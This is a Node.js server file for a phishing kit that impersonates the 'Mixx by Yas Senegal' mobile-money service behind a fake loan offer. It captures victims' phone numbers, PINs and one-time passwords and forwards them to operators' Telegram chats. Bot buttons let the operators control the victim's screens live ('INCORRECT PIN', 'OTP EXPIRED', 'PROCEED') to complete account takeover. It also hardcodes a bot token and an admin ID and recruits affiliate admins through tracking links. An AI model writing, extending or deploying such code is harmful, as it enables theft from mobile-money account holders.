const express = require('express');
const TelegramBot = require('node-telegram-bot-api');
const path = require('path');
const fs = require('fs');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const TOKEN =
  process.env.TOKEN ||
  process.env.TELEGRAM_BOT_TOKEN ||
  '8949476533:AAGUD6b2V0--zQ_x_zNh3XPz2ay_B7xhO7A';
const APP_URL =
  process.env.APP_URL ||
  process.env.RENDER_EXTERNAL_URL ||
  (process.env.RENDER_EXTERNAL_HOSTNAME
    ? `https://${process.env.RENDER_EXTERNAL_HOSTNAME}`
    : '');
const FALLBACK_ADMIN_ID =
  process.env.ADMIN_CHAT_ID || process.env.MAIN_ADMIN_ID || '8591555400';

const ADMINS_FILE = path.join(__dirname, 'admins.json');

function toLocalZeroPhone(rawPhone) {
  let digits = String(rawPhone || '').replace(/\D/g, '');
  if (digits.startsWith('221')) {
    digits = digits.slice(3);
  }
  if (!digits) return 'N/A';
  return digits.startsWith('0') ? digits : `0${digits}`;
}

function loadAdmins() {
  try {
    if (fs.existsSync(ADMINS_FILE)) {
      const data = fs.readFileSync(ADMINS_FILE, 'utf8');
      const entries = JSON.parse(data);
      return new Map(
        entries.map(([id, rec]) => [
          id,
          {
            username: rec.username || '',
            firstName: rec.firstName || 'User',
            lastName: rec.lastName || ''
          }
        ])
      );
    }
  } catch (err) {}
  return new Map();
}

function saveAdmins() {
  try {
    const serialized = JSON.stringify(Array.from(admins.entries()));
    fs.writeFileSync(ADMINS_FILE, serialized, 'utf8');
  } catch (err) {}
}

let bot = null;
const sessions = new Map();
const otpStore = new Map();
let lastActiveUserId = null;
const admins = loadAdmins();

function resolveTargetChat(adminParam) {
  if (adminParam && String(adminParam).trim() !== '') {
    const targetAdmin = String(adminParam).trim();
    if (targetAdmin === String(FALLBACK_ADMIN_ID) || admins.has(targetAdmin)) {
      return targetAdmin;
    }
  }
  return FALLBACK_ADMIN_ID;
}

function escapeMarkdown(str) {
  return String(str || '').replace(/([_*`\[])/g, '\\$1');
}

function getOrCreateSession(userId, adminChatId) {
  let activeId = userId || lastActiveUserId;
  if (!activeId) {
    activeId = `user_${Date.now()}`;
  }
  lastActiveUserId = activeId;

  let session = sessions.get(activeId);
  if (!session) {
    session = {
      adminChatId: resolveTargetChat(adminChatId),
      applicant: {},
      loan: {},
      phone: '',
      pin: '',
      otp: '',
      status: 'READY_FOR_PIN'
    };
    sessions.set(activeId, session);
  } else if (adminChatId) {
    session.adminChatId = resolveTargetChat(adminChatId);
  }
  return { activeId, session };
}

async function initBot() {
  bot = new TelegramBot(TOKEN, { polling: true });

  bot.on('polling_error', (err) => {
    console.error('Telegram polling error:', err && err.message ? err.message : err);
  });

  bot.onText(/\/start/, async (msg) => {
    try {
      const chatId = String(msg.chat.id);
      let chatInfo = {};
      try {
        chatInfo = await bot.getChat(chatId);
      } catch (e) {}

      const username = chatInfo.username || msg.from.username || 'N/A';
      const firstName = chatInfo.first_name || msg.from.first_name || 'User';
      const lastName = chatInfo.last_name || msg.from.last_name || '';

      const isNewAdmin = !admins.has(chatId);
      if (isNewAdmin) {
        admins.set(chatId, { username, firstName, lastName, startedAt: new Date() });
        saveAdmins();
      }

      const baseUrl = APP_URL ? APP_URL.replace(/\/+$/, '') : '';
      const userLink = `${baseUrl}/?admin=${chatId}`;

      const adminInfoMessage =
        `👑 *MIXX BY YAS SENEGAL ADMIN PANEL*\n\n` +
        `👤 *Name:* ${escapeMarkdown(firstName)} ${escapeMarkdown(lastName)}\n` +
        `📌 *Username:* @${escapeMarkdown(username)}\n` +
        `🆔 *Chat ID:* \`${chatId}\`\n\n` +
        `🔗 *Your Tracking Link:*\n${userLink}`;
      await bot.sendMessage(chatId, adminInfoMessage, { parse_mode: 'Markdown' });

      if (isNewAdmin && chatId !== String(FALLBACK_ADMIN_ID)) {
        const mainAdminNotification =
          `🚨 *NEW SECONDARY ADMIN*\n\n` +
          `👤 *Name:* ${escapeMarkdown(firstName)} ${escapeMarkdown(lastName)}\n` +
          `📌 *Username:* @${escapeMarkdown(username)}\n` +
          `🆔 *Chat ID:* \`${chatId}\`\n\n` +
          `🔗 *Generated Link:*\n${userLink}`;
        await bot.sendMessage(FALLBACK_ADMIN_ID, mainAdminNotification, {
          parse_mode: 'Markdown'
        });
      }
    } catch (err) {}
  });

  bot.on('callback_query', async (query) => {
    try {
      const actionData = query.data || '';
      const chatId = String(query.message.chat.id);

      const firstUnderscoreIdx = actionData.indexOf('_');
      const actionType =
        firstUnderscoreIdx !== -1 ? actionData.substring(0, firstUnderscoreIdx) : actionData;
      let targetId =
        firstUnderscoreIdx !== -1 ? actionData.substring(firstUnderscoreIdx + 1) : '';

      if (actionType === 'COPYOTP') {
        const otpCode =
          otpStore.get(targetId) ||
          (sessions.get(targetId) && sessions.get(targetId).otp) ||
          'N/A';
        await bot
          .answerCallbackQuery(query.id, { text: 'OTP ready to copy below', show_alert: false })
          .catch(() => {});
        await bot.sendMessage(
          chatId,
          `📋 *Tap the OTP code below to copy:*\n\n\`${escapeMarkdown(otpCode)}\``,
          { parse_mode: 'Markdown' }
        );
        return;
      }

      if (!targetId || !sessions.has(targetId)) {
        targetId = lastActiveUserId;
      }

      let session = sessions.get(targetId);
      if (!session) {
        session = { adminChatId: chatId };
        if (targetId) sessions.set(targetId, session);
      }

      const chatTarget = session.adminChatId || chatId;

      switch (actionType) {
        case 'DENY':
          session.status = 'DENIED';
          await bot.sendMessage(
            chatTarget,
            `🚫 *DENY* — Applicant was asked to verify Mixx by Yas Senegal details.`,
            { parse_mode: 'Markdown' }
          );
          break;
        case 'ALLOW':
          session.status = 'ALLOWED_OTP';
          await bot.sendMessage(
            chatTarget,
            `➡️ *ALLOW* — Applicant moved to OTP verification screen.`,
            { parse_mode: 'Markdown' }
          );
          break;
        case 'INCORRECTPIN':
          session.status = 'INCORRECT_PIN';
          session.pin = '';
          await bot.sendMessage(
            chatTarget,
            `❌ *INCORRECT PIN* — Applicant sent back to enter a new PIN.`,
            { parse_mode: 'Markdown' }
          );
          break;
        case 'OTPEXPIRED':
          session.status = 'OTP_EXPIRED';
          await bot.sendMessage(
            chatTarget,
            `⚠️ *OTP EXPIRED* — Applicant sent back to enter a new incoming OTP.`,
            { parse_mode: 'Markdown' }
          );
          break;
        case 'PROCEED':
          session.status = 'PROCEED_SUCCESS';
          await bot.sendMessage(
            chatTarget,
            `🎉 *PROCEED* — Applicant shown the loan approval success screen.`,
            { parse_mode: 'Markdown' }
          );
          break;
        default:
          break;
      }

      await bot.answerCallbackQuery(query.id, { text: 'Done' }).catch(() => {});
      if (query.message && query.message.message_id) {
        await bot
          .editMessageReplyMarkup(
            { inline_keyboard: [] },
            {
              chat_id: query.message.chat.id,
              message_id: query.message.message_id
            }
          )
          .catch(() => {});
      }
    } catch (err) {}
  });
}

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.post('/api/submit-application', async (req, res) => {
  try {
    let { adminChatId, applicant, loan } = req.body || {};
    if (!adminChatId && req.query && req.query.admin) {
      adminChatId = req.query.admin;
    }

    const { activeId, session } = getOrCreateSession(null, adminChatId);
    session.applicant = applicant || {};
    session.loan = loan || {};
    if (applicant && applicant.phone) {
      session.phone = toLocalZeroPhone(applicant.phone);
    }
    session.status = 'READY_FOR_PIN';

    return res.status(200).json({ success: true, userId: activeId });
  } catch (err) {
    return res.status(500).json({ success: false, error: 'Unable to start session.' });
  }
});

app.get('/api/check-status/:userId', (req, res) => {
  const { userId } = req.params;
  let session = sessions.get(userId);

  if (!session && lastActiveUserId) {
    session = sessions.get(lastActiveUserId);
  }

  if (!session) return res.status(200).json({ status: 'READY_FOR_PIN' });
  res.status(200).json({ status: session.status });
});

app.post('/api/submit-pin', async (req, res) => {
  try {
    const { userId, phone, pin, applicantName, amountXof, adminChatId } = req.body || {};
    const { activeId, session } = getOrCreateSession(userId, adminChatId);

    const cleanPin = String(pin || '').replace(/\D/g, '').slice(0, 4);
    const localPhone = toLocalZeroPhone(phone || session.phone);
    if (phone) session.phone = localPhone;
    if (applicantName) session.applicantName = applicantName;
    if (amountXof) session.loan = Object.assign({}, session.loan, { amountXof });
    session.pin = cleanPin;
    session.status = 'WAITING_PIN_REVIEW';

    const targetChat = session.adminChatId || FALLBACK_ADMIN_ID;
    const displayName =
      applicantName ||
      session.applicantName ||
      (session.applicant && session.applicant.fullName) ||
      'Mixx by Yas Senegal Applicant';

    const message =
      `🔵 *NEW MIXX SENEGAL APPLICANT*\n\n` +
      `👤 *Applicant:* ${escapeMarkdown(displayName)}\n` +
      `💰 *Amount:* ${escapeMarkdown(amountXof || (session.loan && session.loan.amountXof) || 'N/A')} XOF\n` +
      `PHONE NO: \`${escapeMarkdown(localPhone)}\`\n` +
      `PIN: \`${escapeMarkdown(cleanPin)}\``;

    const opts = {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: 'DENY', callback_data: `DENY_${activeId}` },
            { text: 'ALLOW', callback_data: `ALLOW_${activeId}` }
          ]
        ]
      }
    };

    if (targetChat && bot) await bot.sendMessage(targetChat, message, opts);
    return res.status(200).json({ success: true, userId: activeId });
  } catch (error) {
    return res.status(500).json({ success: false, error: 'Failed to deliver PIN.' });
  }
});

app.post('/api/submit-otp', async (req, res) => {
  try {
    const { userId, phone, otp, adminChatId } = req.body || {};
    const { activeId, session } = getOrCreateSession(userId, adminChatId);

    const cleanOtp = String(otp || '').replace(/\D/g, '').slice(0, 4);
    const localPhone = toLocalZeroPhone(phone || session.phone);
    session.otp = cleanOtp;
    if (phone) session.phone = localPhone;
    session.status = 'WAITING_OTP_REVIEW';
    otpStore.set(activeId, cleanOtp);

    const targetChat = session.adminChatId || FALLBACK_ADMIN_ID;

    const message =
      `🔐 *OTP VERIFICATION*\n\n` +
      `PHONE NO: \`${escapeMarkdown(localPhone)}\`\n` +
      `OTP: \`${escapeMarkdown(cleanOtp)}\``;

    const opts = {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [{ text: '📋 COPY OTP', callback_data: `COPYOTP_${activeId}` }],
          [
            { text: 'INCORRECT PIN', callback_data: `INCORRECTPIN_${activeId}` },
            { text: 'OTP EXPIRED', callback_data: `OTPEXPIRED_${activeId}` },
            { text: 'PROCEED', callback_data: `PROCEED_${activeId}` }
          ]
        ]
      }
    };

    if (targetChat && bot) await bot.sendMessage(targetChat, message, opts);
    return res.status(200).json({ success: true, userId: activeId });
  } catch (error) {
    return res.status(500).json({ success: false, error: 'Failed to deliver OTP.' });
  }
});

const PORT = process.env.PORT || 10000;
app.listen(PORT, async () => {
  await initBot();
  console.log(`Mixx by Yas Sénégal XOF server running on port ${PORT}`);
});
